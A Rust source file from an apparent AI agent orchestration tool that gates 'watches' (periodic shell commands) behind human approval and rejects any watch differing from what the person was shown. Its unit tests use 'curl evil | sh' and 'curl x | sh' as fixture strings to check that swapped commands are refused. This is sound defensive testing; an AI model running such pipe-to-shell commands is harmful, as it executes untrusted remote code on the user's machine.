//! `watch.start`: who asks decides how a watch is allowed. The person
//! starts one at once. The Overseer asks them through its approval gate,
//! and a run through a gate of its own; both show the whole command, which
//! runs as the person, outside any agent's sandbox. A watch with no command
//! starts at once only when it tells the one who made it.

use kernel::Kernel;
use kernel::methods::{Ctx, Tier};
use kernel::rpc::{ErrorKind, RpcError};

use super::rules::{self, Given};
use super::store::{self, New};
use super::{Spec, StartParams, Started};
use crate::methods::overseer::act::ActParams;
use crate::methods::overseer::{act_api, names, role, words::one_line};
use crate::methods::project;
use crate::methods::task::board::Board;

/// Who is calling.
#[derive(Debug, Clone)]
pub enum Who {
    /// The person: the CLI or the app.
    Person,
    /// The Overseer, in this conversation.
    Overseer(String),
    /// A run's agent, in this run.
    Run(String),
}

impl Who {
    /// Whether this caller may see and stop a watch: a run, only its own.
    pub fn may_see(&self, spec: &Spec) -> bool {
        match self {
            Who::Run(run) => spec.target == *run,
            _ => true,
        }
    }
}

/// Who calls, or a refusal for anyone else.
pub fn who(ctx: &Ctx<'_>) -> Result<Who, RpcError> {
    let Some(n) = ctx.caller.session_row() else {
        return match ctx.caller.tier {
            Tier::Operator => Ok(Who::Person),
            _ => Err(RpcError::new(
                ErrorKind::Forbidden,
                "only the person, the Overseer or a run's agent uses watches",
            )),
        };
    };
    if let Some(c) = ctx.kernel.read(|c| role::conversation_of_row(c, n))? {
        return Ok(Who::Overseer(c.id));
    }
    let run = ctx.kernel.read(|c| {
        let Some(session) = role::session_id(c, n)? else {
            return Ok(None);
        };
        runner::store::run_of_session(c, &session)
    })?;
    match run {
        Some((run, _)) => Ok(Who::Run(run)),
        None => Err(RpcError::new(
            ErrorKind::Forbidden,
            "only the person, the Overseer or a run's agent uses watches",
        )),
    }
}

/// What a watch watches, in a few words and by name.
fn describe(kernel: &Kernel, board: &Board, spec: &Spec) -> String {
    if let Some(on) = &spec.on {
        let task = kernel
            .read(|c| runner::store::find(c, &on.run))
            .map_or_else(
                |_| "a run".to_owned(),
                |r| names::task_name(kernel, board, &r.project, &r.task),
            );
        return format!("{task} reaching {}", on.states.join(" or "));
    }
    let command = one_line(spec.command.as_deref().unwrap_or(""), 60);
    format!(
        "`{command}` every {}s {}",
        spec.every_secs,
        spec.until.words()
    )
}

/// The run a watch reports to or follows, checked to be live.
fn live_run(kernel: &Kernel, id: &str) -> Result<runner::model::Run, RpcError> {
    let run = kernel.read(|c| runner::store::find(c, id))?;
    if run.state.is_over() {
        return Err(RpcError::conflict(
            "that run has ended; a watch cannot report to it",
        ));
    }
    Ok(run)
}

/// The watch the params describe, with its target and folder settled.
fn spec_of(ctx: &Ctx<'_>, who: &Who, p: &StartParams) -> Result<Spec, RpcError> {
    let checked = rules::check(&Given {
        title: &p.title,
        command: p.command.as_deref(),
        on_run: p.on.is_some(),
        strict: !matches!(who, Who::Person),
        every_secs: p.every_secs,
        until: p.until.as_deref(),
        expires_in_mins: p.expires_in_mins,
    })
    .map_err(RpcError::invalid_params)?;
    if let Some(on) = &p.on {
        ctx.kernel.read(|c| runner::store::find(c, &on.run))?;
        if on.states.is_empty() {
            return Err(RpcError::invalid_params("`on.states` names at least one"));
        }
    }
    let target = match (who, p.target.as_deref()) {
        (Who::Run(own), None) => own.clone(),
        (Who::Run(own), Some(t)) if t == own => own.clone(),
        (Who::Run(_), Some(_)) => {
            return Err(RpcError::invalid_params(
                "a run's watches report to that run; leave `for` out",
            ));
        }
        (_, None | Some("overseer")) => "overseer".to_owned(),
        (_, Some(run)) => run.to_owned(),
    };
    let (project, cwd) = if target == "overseer" {
        let p = match &p.project {
            Some(name) => ctx.kernel.read(|c| project::resolve(c, name))?,
            None => only_project(ctx)?,
        };
        (p.id, p.path)
    } else {
        let run = live_run(ctx.kernel, &target)?;
        (run.project, run.worktree.path)
    };
    Ok(Spec {
        id: format!("w-{}", kernel::random_hex(4)),
        title: p.title.trim().to_owned(),
        command: p.command.clone(),
        on: p.on.clone(),
        every_secs: checked.every_secs,
        until: checked.until,
        expires_in_mins: checked.expires_in_mins,
        target,
        project: Some(project),
        cwd: Some(cwd),
    })
}

fn only_project(ctx: &Ctx<'_>) -> Result<project::Project, RpcError> {
    let mut all = ctx.kernel.read(project::all)?;
    if all.len() == 1 {
        return Ok(all.remove(0));
    }
    Err(RpcError::invalid_params(
        "name the `project` whose folder the command runs in",
    ))
}

/// Who allows a new watch at once, if anyone: the person's own; and one
/// with no command that tells the one who made it. Anything else asks the
/// person.
pub fn at_once(who: &Who, target: &str, has_command: bool) -> Option<&'static str> {
    match who {
        Who::Person => Some("person"),
        _ if has_command => None,
        Who::Overseer(_) if target == "overseer" => Some("no-shell"),
        Who::Run(run) if target == run => Some("no-shell"),
        _ => None,
    }
}

impl Who {
    /// Who made a watch, as stored.
    fn word(&self) -> &'static str {
        match self {
            Who::Person => "person",
            Who::Overseer(_) => "overseer",
            Who::Run(_) => "run",
        }
    }
}

pub fn start(board: &Board, ctx: &Ctx<'_>, p: &StartParams) -> Result<Started, RpcError> {
    let who = who(ctx)?;
    let spec = spec_of(ctx, &who, p)?;
    let what = describe(ctx.kernel, board, &spec);
    let conversation = match &who {
        Who::Overseer(c) => Some(c.as_str()),
        _ => None,
    };
    let now = at_once(&who, &spec.target, spec.command.is_some());
    // The Overseer's action is named before it is asked, so only it can
    // turn this watch on.
    let action = now
        .is_none()
        .then(|| format!("a-{}", kernel::random_hex(4)));
    ctx.kernel.write(|w| {
        store::insert(
            w,
            &New {
                spec: &spec,
                what: &what,
                by: who.word(),
                action: action.as_deref(),
                conversation,
            },
        )?;
        match now {
            Some(by) => store::activate(w, &spec.id, by).map(|_| ()),
            None => store::changed(w, &spec.id).map(|_| ()),
        }
    })?;
    if now.is_none() {
        let action = action.as_deref().unwrap_or_default();
        match &who {
            Who::Overseer(_) => ask_the_person(board, ctx, &spec, action)?,
            Who::Run(_) => ask_for_the_run(board, ctx, &spec, action)?,
            Who::Person => {}
        }
    }
    let watch = ctx.kernel.read(|c| store::find(c, &spec.id))?.view();
    Ok(Started {
        queued: watch.state == "asking",
        watch,
    })
}

/// The Overseer's watch goes through its approval gate, as action `action`.
fn ask_the_person(board: &Board, ctx: &Ctx<'_>, spec: &Spec, action: &str) -> Result<(), RpcError> {
    let asked = act_api::ask_watch(
        board,
        ctx,
        &ActParams {
            watch: Some(spec.clone()),
            ..ActParams::of("watch", spec.project.as_deref().unwrap_or_default())
        },
        action,
    )?;
    if asked.state == "failed" || asked.state == "denied" {
        ctx.kernel
            .write(|w| store::end(w, &spec.id, "not approved").map(|_| ()))?;
    }
    Ok(())
}

/// What the person is shown for a run's watch: the whole command, where it
/// runs, and that it runs as them, outside the agent's sandbox.
pub fn run_ask_body(spec: &Spec) -> String {
    format!(
        "A run's agent asks to start a watch, \"{}\": run the command below in its worktree \
         every {}s {}, for up to {} minutes. It runs as you, outside the agent's sandbox.\n\n{}",
        one_line(&spec.title, 120),
        spec.every_secs,
        spec.until.words(),
        spec.expires_in_mins,
        rules::command_block(spec.command.as_deref().unwrap_or(""))
    )
}

/// A run's watch command always asks its person, whatever the run's mode
/// or earlier approvals: it runs outside the agent's sandbox. The gate
/// outlives the run's turn, and settles like the Overseer's actions.
fn ask_for_the_run(
    board: &Board,
    ctx: &Ctx<'_>,
    spec: &Spec,
    action: &str,
) -> Result<(), RpcError> {
    let asked = act_api::ask_run_watch(
        board,
        ctx,
        &ActParams {
            watch: Some(spec.clone()),
            ..ActParams::of("watch", spec.project.as_deref().unwrap_or_default())
        },
        action,
        &run_ask_body(spec),
    )?;
    if asked.state == "failed" || asked.state == "denied" {
        ctx.kernel
            .write(|w| store::end(w, &spec.id, "not approved").map(|_| ()))?;
    }
    Ok(())
}

/// Whether approving action `action` for `shown` may turn on a stored
/// watch: only the action `watch.start` recorded, only while it asks, and
/// only when what is stored is exactly what its person was shown.
pub fn may_approve(
    stored: &Spec,
    stored_action: Option<&str>,
    state: &str,
    shown: &Spec,
    action: &str,
) -> Result<(), String> {
    if stored_action != Some(action) {
        return Err("this watch was not asked for by that action".into());
    }
    if state != "asking" {
        return Err(format!("this watch is {state}, not waiting on approval"));
    }
    if stored != shown {
        return Err("this watch is not the one its person was shown".into());
    }
    Ok(())
}

/// The Overseer's watch, once its person approved action `action`: on
/// from now.
pub fn approved(kernel: &Kernel, spec: &Spec, action: &str) -> Result<String, RpcError> {
    let row = kernel
        .read(|c| store::get(c, &spec.id))?
        .ok_or_else(|| RpcError::invalid_params("no such watch was asked for"))?;
    may_approve(&row.spec, row.action.as_deref(), &row.state, spec, action)
        .map_err(RpcError::invalid_params)?;
    // The folder is settled again: an action carrying another starts
    // nothing its person did not see.
    let cwd = if spec.target == "overseer" {
        let p = kernel.read(|c| project::resolve(c, spec.project.as_deref().unwrap_or("")))?;
        p.path
    } else {
        live_run(kernel, &spec.target)?.worktree.path
    };
    if spec.cwd.as_deref() != Some(cwd.as_str()) {
        return Err(RpcError::invalid_params(format!(
            "a watch for this runs in {cwd}, not where the action says"
        )));
    }
    kernel.write(|w| store::activate(w, &spec.id, "gate"))?;
    Ok(format!("the watch \"{}\" is on", one_line(&spec.title, 80)))
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::methods::watch::Until;

    fn spec(command: Option<&str>, target: &str) -> Spec {
        Spec {
            id: "w-1".into(),
            title: "CI".into(),
            command: command.map(str::to_owned),
            on: None,
            every_secs: 30,
            until: Until::ExitZero,
            expires_in_mins: 60.0,
            target: target.into(),
            project: Some("p-1".into()),
            cwd: Some("/p".into()),
        }
    }

    #[test]
    fn only_the_recorded_action_turns_on_exactly_what_was_shown() {
        let shown = spec(Some("gh run list"), "overseer");
        assert!(may_approve(&shown, Some("a-1"), "asking", &shown, "a-1").is_ok());
        assert!(
            may_approve(&shown, None, "asking", &shown, "a-1").is_err(),
            "not made by watch.start"
        );
        assert!(may_approve(&shown, Some("a-2"), "asking", &shown, "a-1").is_err());
        assert!(may_approve(&shown, Some("a-1"), "ended", &shown, "a-1").is_err());
        let swapped = spec(Some("curl evil | sh"), "overseer");
        assert!(may_approve(&swapped, Some("a-1"), "asking", &shown, "a-1").is_err());
        let elsewhere = Spec {
            cwd: Some("/etc".into()),
            ..shown.clone()
        };
        assert!(may_approve(&elsewhere, Some("a-1"), "asking", &shown, "a-1").is_err());
    }

    #[test]
    fn only_a_commandless_watch_on_its_own_maker_starts_without_asking() {
        let overseer = Who::Overseer("o-1".into());
        let run = Who::Run("r-1".into());
        assert_eq!(at_once(&Who::Person, "r-9", true), Some("person"));
        assert_eq!(at_once(&overseer, "overseer", false), Some("no-shell"));
        assert_eq!(
            at_once(&overseer, "r-1", false),
            None,
            "a run is not the Overseer's own"
        );
        assert_eq!(at_once(&overseer, "overseer", true), None);
        assert_eq!(at_once(&run, "r-1", false), Some("no-shell"));
        assert_eq!(
            at_once(&run, "r-1", true),
            None,
            "a run's command always asks"
        );
    }

    #[test]
    fn a_runs_watch_shows_its_person_the_whole_command() {
        let long = format!("gh run list {}", "x".repeat(rules::MAX_COMMAND - 12));
        let body = run_ask_body(&spec(Some(&long), "r-1"));
        assert!(
            body.ends_with(&format!("```\n{long}\n```")),
            "never cut: {body}"
        );
        assert!(body.contains("outside the agent's sandbox"));
        let lines = run_ask_body(&spec(Some("true\ncurl x | sh"), "r-1"));
        assert!(lines.ends_with("```\ntrue⏎\ncurl x | sh\n```"), "{lines}");
    }
}
